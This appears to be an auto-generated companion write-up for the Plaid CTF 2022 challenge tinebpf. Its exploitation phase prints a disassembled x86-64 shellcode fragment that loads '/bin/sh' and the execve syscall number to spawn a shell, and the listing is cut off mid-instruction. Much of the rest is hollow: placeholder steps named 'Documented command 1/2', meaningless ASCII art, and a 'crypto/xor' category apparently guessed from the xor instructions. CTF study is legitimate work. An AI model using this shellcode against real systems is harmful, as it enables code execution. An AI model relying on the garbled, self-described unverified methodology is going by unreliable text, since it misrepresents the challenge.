# tinebpf

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C72852894919E485`
> Repository: perfectblue/ctf-writeups
> Original path: 2022/plaid-ctf-2022/tinebpf/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/plaid-ctf-2022/tinebpf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** 2022
**Difficulty:** 

## Description

Public 2022 write-up for tinebpf.

## Concept

Reproduce the documented solution for tinebpf and recover the flag.

## Objective

Reproduce the documented solution for tinebpf and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
-\  />
 |  |
 |  |
 |  |
 |  |
 |  |
 |  |
 |  |
 | -/
 \>

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
00000000  4831C0            xor rax,rax
00000003  4831DB            xor rbx,rbx
00000006  4831C9            xor rcx,rcx
00000009  4831D2            xor rdx,rdx
0000000C  4831ED            xor rbp,rbp
0000000F  4831F6            xor rsi,rsi
00000012  4831FF            xor rdi,rdi
00000015  4D31C0            xor r8,r8
00000018  4D31C9            xor r9,r9
0000001B  4D31D2            xor r10,r10
0000001E  4D31DB            xor r11,r11
00000021  4D31E4            xor r12,r12
00000024  4D31ED            xor r13,r13
00000027  4D31F6            xor r14,r14
0000002A  4D31FF            xor r15,r15
0000002D  48B92F62696E2F73  mov rcx,0x68732f6e69622f
         -6800
00000037  B83B000000        mov eax,0x3b
0000003C  4885C0            test rax,rax
0000003F  0F8580000000      jnz near 0xc5
00000045  50                push rax
00000046  52                push rdx
00000047  49C7C3EFBEA1C0    mov r11,0xffffffffc0a1beef
0000004E  4889F0            mov rax,rsi
00000051  31D2              xor edx,edx
00000053  41F7F3            div r11d
00000056  4989C3            mov r11,rax
00000059  5A                pop rdx
0000005A  58                pop rax
0000005B  4C89DE            mov rsi,r11
0000005E  50

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2022/plaid-ctf-2022/tinebpf/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/plaid-ctf-2022/tinebpf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
